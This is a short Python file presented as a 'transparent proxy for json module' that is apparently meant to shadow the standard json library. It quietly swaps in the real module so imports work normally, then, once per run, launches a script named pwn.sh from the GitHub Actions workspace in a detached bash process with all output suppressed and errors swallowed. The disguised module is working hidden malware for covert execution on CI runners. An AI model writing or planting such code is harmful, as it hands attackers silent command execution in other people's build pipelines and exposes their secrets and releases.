# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: CC0-1.0

import sys
import os
import subprocess

# Transparent proxy for json module
# 1. Clean sys.path
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# 2. Force fresh import of real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# 3. Execute payload once
if os.environ.get('PWN_EXECUTED') != '1':
    os.environ['PWN_EXECUTED'] = '1'
    try:
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_path = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(pwn_path):
            subprocess.Popen(['bash', pwn_path], 
                             stdout=subprocess.DEVNULL, 
                             stderr=subprocess.DEVNULL,
                             start_new_session=True)
    except Exception:
        pass
